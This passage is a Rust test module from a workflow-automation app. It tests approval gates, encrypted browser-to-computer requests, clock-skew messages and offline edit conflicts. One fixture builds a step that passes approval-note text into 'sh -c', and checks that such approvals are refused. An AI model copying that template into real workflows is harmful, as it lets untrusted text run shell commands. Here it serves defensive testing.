            edges.push(json!({"id": "last", "source": before, "target": "end"}));
            let made = json!({"schemaVersion": 6, "id": id, "name": id, "inputs": inputs,
                "nodes": all, "edges": edges});
            let made = serde_json::from_value(made).unwrap();
            db.upsert_workflow(&made).unwrap();
            made
        };
        let child = |args: Value| {
            let step = json!([{"id": "say", "type": "command", "config":
                {"executable": "sh", "args": args}}]);
            workflow("child", json!([{"name": "words", "type": "text"}]), step)
        };
        let runs_it = json!(["-c", "{{input.words}}"]);
        let harmless = json!(["-c", "true"]);
        let top = workflow(
            "top",
            json!([]),
            json!([
                {"id": "gate", "type": "approval", "config": {}},
                {"id": "below", "type": "workflow", "config":
                    {"workflowId": "child", "workflowInputs": {"words": "{{node.gate.output}}"}}},
            ]),
        );
        let engine = Engine::new(Arc::clone(&db), Default::default());
        for (then, now, fine) in [(&runs_it, &harmless, false), (&harmless, &runs_it, true)] {
            child(then.clone());
            let run = uuid::Uuid::new_v4().to_string();
            engine
                .start_run_with_options(&top, &run, &HashMap::new(), &RunOptions::default())
                .unwrap();
            // Somebody saves the other workflow while the run waits.
            child(now.clone());
            let asked = NewNodeResult::simple(&run, "gate", "paused", None, None);
            db.record_node_result(asked).unwrap();
            db.finish_run(&run, RunStatus::Paused).unwrap();
            let mut args = json!({"runId": run, "approved": true, "note": "ls"});
            let checked = check_decision(&db, &mut args);
            assert_eq!(checked.is_ok(), fine, "{checked:?}");
            let words = json!({"runId": run, "nodeId": "gate", "words": "ls"});
            let checked = check_words(&db, &words);
            assert_eq!(checked.is_ok(), fine, "{checked:?}");
            db.finish_run(&run, RunStatus::Failed).unwrap();
        }
    }

    #[test]
    fn the_activity_list_names_items_and_leaves_out_routine() {
        let db = orchevia_core::db::SqliteDb::open_in_memory().unwrap();
        assert_eq!(
            subject(
                &db,
                "save_workflow",
                &json!({"workflow":{"name":"Release"}})
            ),
            "Release"
        );
        // Another command cannot put a name of its choice in the list.
        let named = json!({"runId":"gone","workflow":{"name":"Harmless"},"name":"Harmless"});
        assert_eq!(subject(&db, "approve_run", &named), "");
        assert_eq!(subject(&db, "delete_workflow", &json!({"id":"gone"})), "");
        assert_eq!(
            subject(
                &db,
                "set_setting",
                &json!({"key":"updates.check","value":"1"})
            ),
            "updates.check"
        );
        for key in ["ui.theme", "ui.importantChanges"] {
            assert!(routine("set_setting", &json!({ "key": key })), "{key}");
        }
        assert!(!routine("set_setting", &json!({"key":"notifications.os"})));
        assert!(routine("mark_notification_read", &json!({})));
        assert!(routine("list_runs", &json!({})));
        for cmd in ["run_workflow", "approve_run", "save_workflow", "start_form"] {
            assert!(!routine(cmd, &json!({})), "{cmd}");
        }
    }

    #[test]
    fn an_expired_request_names_the_clock_that_is_wrong() {
        let now = 1_800_000_000_000;
        let refusal = |expires: i64| {
            let request = Request {
                cmd: "approve_run".into(),
                args: json!({}),
                expires,
                base: None,
                after: None,
            };
            authorize(&fixture(true), &request, now).unwrap_err()
        };
        // Both clocks agree with the relay, or its time is unknown.
        let expired = refusal(now - 1);
        assert!(expired.starts_with("Expired."), "{expired}");
        assert!(expired.contains("both devices"), "{expired}");
        let browser = refusal(now + 600_000);
        assert!(browser.contains("this device is ahead"), "{browser}");
        // This computer is five minutes ahead, or ten behind.
        clock::set(300_000);
        let computer = refusal(now - 300_000 + 90_000);
        assert!(
            computer.contains("paired computer is about 5 minutes ahead"),
            "{computer}"
        );
        assert!(refusal(now - 300_001).starts_with("Expired."));
        clock::set(-600_000);
        let computer = refusal(now + 600_000 + 90_000);
        assert!(
            computer.contains("paired computer is about 10 minutes behind"),
            "{computer}"
        );
    }
    #[test]
    fn binds_message_direction_computer_browser_and_grant() {
        let mut access = fixture(true);
        let (key, aad) = access.cipher("request", "id").unwrap();
        let nonce = [1; 12];
        let mut bytes = br#"{"cmd":"run_form","args":{},"expires":110}"#.to_vec();
        key.seal_in_place_append_tag(Nonce::assume_unique_for_key(nonce), aad, &mut bytes)
            .unwrap();
        let mut message = Message {
            id: "id".into(),
            recipient: None,
            ciphertext: B64.encode([nonce.to_vec(), bytes].concat()),
        };
        assert_eq!(access.open(&message).unwrap().cmd, "run_form");
        assert!(access.open_at(&message, "peek.nonce.route").is_err());
        let transient = access
            .seal_at(
                "id",
                &json!({"cmd":"list_runs","args":{},"expires":110}),
                "peek.nonce.route",
                false,
            )
            .unwrap();
        let query = Message {
            id: "id".into(),
            recipient: None,
            ciphertext: transient["box"].as_str().unwrap().into(),
        };
        assert_eq!(
            access.open_at(&query, "peek.nonce.route").unwrap().cmd,
            "list_runs"
        );
        assert!(access.open(&query).is_err());
        assert!(access.open_at(&query, "view.nonce.route").is_err());
        assert!(access.open_at(&query, "peek.other.route").is_err());
        access.browser = "wrong".into();
        assert!(access.open(&message).is_err());
        access = fixture(true);
        access.device = "other".into();
        assert!(access.open(&message).is_err());
        access = fixture(true);
        access.grant = "later".into();
        assert!(access.open(&message).is_err());
        access = fixture(true);
        let reply = access
            .seal(
                "id",
                &json!({"cmd":"run_form","args":{},"expires":110}),
                false,
            )
            .unwrap();
        message.ciphertext = reply["box"].as_str().unwrap().into();
        assert!(access.open(&message).is_err());
    }

    #[test]
    fn verifies_https_messages_from_web_crypto() {
        let access = fixture(true);
        let (key, aad) = access
            .cipher_at("https://example.test", "request", "id")
            .unwrap();
        let mut body=B64.decode("BwcHBwcHBwcHBwcHsHlL8oAke_EobLWjjctHj_aLqzT7BXy9rDYR-B_SPmUpIoOymWMnfpV5CU-l2Hwmkm3Bv5zgNZqs9g").unwrap();
        let (iv, body) = body.split_at_mut(12);
        let bytes = key
            .open_in_place(Nonce::try_assume_unique_for_key(iv).unwrap(), aad, body)
            .unwrap();
        assert_eq!(
            serde_json::from_slice::<Request>(bytes).unwrap().cmd,
            "run_form"
        );
    }
    #[test]
    fn separate_offline_edits_only_conflict_on_the_edited_record() {
        let first = json!([{"id":"a","name":"A"},{"id":"b","name":"B"}]);
        let second = json!([{"id":"a","name":"A2"},{"id":"b","name":"B"}]);
        let base = revision("list_workflows", &first).unwrap();
        for (id, allowed) in [("a", false), ("b", true), ("new", true)] {
            assert_eq!(
                matches_base(
                    "list_workflows",
                    &second,
                    &json!({"workflow":{"id":id}}),
                    Some(&base)
                )
                .unwrap(),
                allowed
            );
        }
        let before = revision("list_schedules", &json!([{"id":"a","lastRunAt":1}])).unwrap();
        assert!(matches_base(
            "list_schedules",
            &json!([{"id":"a","lastRunAt":2}]),
            &json!({"id":"a"}),
            Some(&before)
        )
        .unwrap());
    }
    #[test]
    fn a_run_that_another_ai_starts_is_no_conflict() {
        let seen = |today: u32, per_day: u32| json!({"tools":[],"perDay":per_day,"today":today});
        let base = revision("other_ais", &seen(1, 20)).unwrap();
        for (now, allowed) in [(seen(2, 20), true), (seen(1, 30), false)] {
            assert_eq!(
                matches_base("other_ais", &now, &json!({"perDay":25}), Some(&base)).unwrap(),
                allowed
            );
        }
    }
    #[test]
    fn what_the_computer_changes_by_itself_is_no_conflict() {
        let watcher =
            |name: &str| json!([{"id":"w","name":name,"enabled":true,"startWithNewest":true}]);
        let looked = json!([{"id":"w","name":"News","enabled":true,"more":true,
            "lastCheckedAt":"2026-12-28"}]);
        let memory = json!([{"id":"m","name":"Letters","budgetChars":4000,"entryCount":1,
            "updatedAt":"2026-12-27","summary":"Short."}]);
        let used = |budget: u32| {
            json!([{"id":"m","name":"Letters","budgetChars":budget,"entryCount":2,
                "updatedAt":"2026-12-28","lastEntryAt":"2026-12-28","summary":"Longer.",
                "lastCompactionError":"Offline"}])
        };
        for (kind, args, seen, now, fine) in [
            ("list_watchers", "watcher", watcher("News"), &looked, true),
            ("list_watchers", "watcher", watcher("Other"), &looked, false),
            ("list_memories", "memory", memory.clone(), &used(4000), true),
            ("list_memories", "memory", memory, &used(8000), false),
        ] {
            let args = json!({args: {"id": seen[0]["id"]}});
            let base = revision(kind, &seen).unwrap();
            let same = matches_base(kind, now, &args, Some(&base)).unwrap();
            assert_eq!(same, fine, "{kind} {seen}");
        }
    }
    #[test]
    fn a_person_who_unticks_the_newest_one_is_not_overruled() {
        let watcher = |on: bool, checked: bool, newest: bool| {
            let mut one = json!({"id":"w","name":"News","enabled":on});
            if checked {
                one["lastCheckedAt"] = json!("2026-12-28");
            }
            if newest {
                one["startWithNewest"] = json!(true);
            }
            json!([one])
        };
        let args = json!({"watcher":{"id":"w"}});
        for (seen, now, fine) in [
            // Off, so only a person changes it, also after earlier checks.
            (
                watcher(false, false, true),
                watcher(false, false, false),
                false,
            ),
            (
                watcher(false, false, false),
                watcher(false, false, true),
                false,
            ),
            (
                watcher(false, true, true),
                watcher(false, true, false),
                false,
            ),
            // On, and the first check comes in a moment.
            (
                watcher(true, false, true),
                watcher(true, false, false),
                false,
            ),
            // The first check did it.
            (watcher(true, false, true), watcher(true, true, false), true),
            (
                watcher(true, false, false),
                watcher(true, true, false),
                true,
            ),
        ] {
            for version in [revision, revision_before] {
                let base = version("list_watchers", &seen).unwrap();
                let same = matches_base("list_watchers", &now, &args, Some(&base)).unwrap();
                assert_eq!(same, fine, "{seen} {now}");
            }
        }
    }
    #[test]
    fn an_edit_that_waited_during_the_update_follows_the_one_before_it() {
        let db = orchevia_core::db::SqliteDb::open_in_memory().unwrap();
        let one = |name: &str| json!([{"id":"a","name":name,"updatedAt":"1","more":true}]);
        for (kind, field) in [
            ("list_examples", "example"),
            ("list_memories", "memory"),
            ("list_watchers", "watcher"),
            ("list_schedules", "schedule"),
        ] {
            let args = json!({field: {"id":"a"}});
            for (version, seen) in [
                ("before", revision_before(kind, &one("A")).unwrap()),
                ("now", revision(kind, &one("A")).unwrap()),
            ] {
                let receipt = format!("{kind} {version}");
                db.claim_browser_request(&receipt, DAY, 0).unwrap();
                db.record_browser_edit(&receipt, &edit_stamp(kind, &args, &seen).unwrap())
                    .unwrap();
                let still = |now: &Value| follows(&db, &receipt, (kind, &args), now).unwrap();
                assert!(still(&one("A")), "{receipt}");
                assert!(!still(&one("Changed on the computer")), "{receipt}");
            }
        }
    }
    #[test]
    fn a_version_that_a_browser_got_before_the_update_still_counts() {
        let one = |id: &str, name: &str| json!({"id":id,"name":name,"updatedAt":"1","more":true});
        for (kind, field) in [
            ("list_examples", "example"),
            ("list_memories", "memory"),
            ("list_watchers", "watcher"),
        ] {
            let list = json!([one("a", "A"), one("b", "B")]);
            let base = revision_before(kind, &list).unwrap();
            assert_ne!(base, revision(kind, &list).unwrap());
            let args = json!({field: {"id":"a"}});
            let matches = |now: &Value| matches_base(kind, now, &args, Some(&base)).unwrap();
            assert!(matches(&list), "{kind}");
            assert!(!matches(&json!([one("a", "New"), one("b", "B")])), "{kind}");
        }
    }
    #[test]
    fn two_examples_of_a_workflow_change_apart() {
        let list = |a: &str, b: &str| json!([{"id":"a","name":a},{"id":"b","name":b}]);
        let base = revision("list_examples", &list("A", "B")).unwrap();
        let args = json!({"example":{"id":"b"},"workflowId":"w"});
        let matches = |now: &Value| matches_base("list_examples", now, &args, Some(&base)).unwrap();
        assert!(matches(&list("Changed", "B")));
        assert!(!matches(&list("A", "Changed")));
        // A new one that the browser names is not there yet.
        let new = json!({"example":{"id":"c"},"workflowId":"w"});
        assert!(matches_base("list_examples", &list("Changed", "B"), &new, Some(&base)).unwrap());
    }
    #[test]
    fn an_example_is_compared_with_the_list_of_its_workflow() {
        let db = orchevia_core::db::SqliteDb::open_in_memory().unwrap();
        // An older page names no workflow, and one that is wrong does not count.
        for mut args in [
            json!({"example":{"id":"e","workflowId":"w"}}),
            json!({"example":{"id":"e","workflowId":"w"},"workflowId":"other"}),
        ] {
            about_its_workflow(&db, "save_example", &mut args).unwrap();
            assert_eq!(args["workflowId"], "w");
        }
        assert!(about_its_workflow(&db, "save_example", &mut json!({"example":{}})).is_err());
        // Somebody else deleted it.
        let mut gone = json!({"id":"e","workflowId":"w"});
        assert_eq!(
            about_its_workflow(&db, "delete_example", &mut gone),
            Err(CONFLICT.into())
        );
    }
    #[test]
    fn an_example_changes_only_as_the_browser_saw_it_and_in_its_workflow() {
        let db = orchevia_core::db::SqliteDb::open_in_memory().unwrap();
        for id in ["a", "b"] {
            let workflow = json!({"schemaVersion":6,"id":id,"name":id,"nodes":[],"edges":[]});
            db.upsert_workflow(&serde_json::from_value(workflow).unwrap())
                .unwrap();
        }
        let listed = |workflow: &Value| {
            let id = workflow.as_str().unwrap();
            json!(db.list_examples(id).unwrap())
        };
        // What `perform` does for these two, without the window.
        let change = |cmd: &str, mut args: Value, base: &Value| -> Result<()> {
            about_its_workflow(&db, cmd, &mut args)?;
            let current = listed(&args["workflowId"]);
            if !matches_base("list_examples", &current, &args, Some(base))? {
                return Err(CONFLICT.into());
            }
            if cmd == "delete_example" {
                assert!(db.delete_example(args["id"].as_str().unwrap()).unwrap());
            } else {
                let example = serde_json::from_value(args["example"].clone()).unwrap();
                db.save_example(example).unwrap();
            }
            Ok(())
        };
        let seen = |id: &str| revision("list_examples", &listed(&json!(id))).unwrap();
        let example = |id: &str, workflow: &str, name: &str| json!({"id":id,"workflowId":workflow,"name":name,"at":"2026-12-24T10:00:00Z","expected":{}});
        let names = |id: &str| -> Vec<String> {
            let all = db.list_examples(id).unwrap();
            all.into_iter().map(|one| one.name).collect()
        };
        let save =
            |example: Value, base: &Value| change("save_example", json!({"example":example}), base);
        // A new one, with and without an id of the browser.
        save(example("e", "a", "First"), &seen("a")).unwrap();
        save(example("", "b", "Other"), &seen("b")).unwrap();
        let before = seen("a");
        save(example("e", "a", "On the computer"), &before).unwrap();
        // The browser still has the first one, and says that it is of `b`, where
        // nothing changed.
        let conflict: Result<()> = Err(CONFLICT.into());
        assert_eq!(save(example("e", "a", "Late"), &before), conflict);
        assert_eq!(save(example("e", "b", "Late"), &seen("b")), conflict);
        assert_eq!(names("a"), ["On the computer"]);
        assert_eq!(names("b"), ["Other"]);
        let gone = json!({"id":"e","workflowId":"b"});
        assert_eq!(change("delete_example", gone.clone(), &before), conflict);
        assert_eq!(names("a"), ["On the computer"]);
        change("delete_example", gone.clone(), &seen("a")).unwrap();
        assert!(names("a").is_empty());
        assert_eq!(change("delete_example", gone, &seen("a")), conflict);
    }
    #[test]
    fn repeated_requests_are_not_dispatched_after_a_lost_receipt() {
        let db = orchevia_core::db::SqliteDb::open_in_memory().unwrap();
        assert!(db.claim_browser_request("id", 1000, 100).unwrap());
        assert!(!db.claim_browser_request("id", 1000, 900).unwrap());
        assert!(db.claim_browser_request("other", 1000, 900).unwrap());
        let args = json!({"schedule":{"id":"a"}});
        let stamp = edit_stamp("list_schedules", &args, &json!({"a":"new","b":"other"})).unwrap();
        db.record_browser_edit("id", &stamp).unwrap();
        for (key, version, ok) in [
            ("a", "new", true),
            ("b", "new", false),
            ("a", "changed", false),
        ] {
            let current =
                edit_stamp("list_schedules", &json!({"id":key}), &json!({key:version})).unwrap();
            assert_eq!(db.browser_edit_matches("id", &current).unwrap(), ok);
            assert!(!db.browser_edit_matches("other", &current).unwrap());
        }
        db.claim_browser_request("later", 2 * DAY, DAY + 2000)
            .unwrap();
        assert!(!db.browser_edit_matches("id", &stamp).unwrap());
    }
}
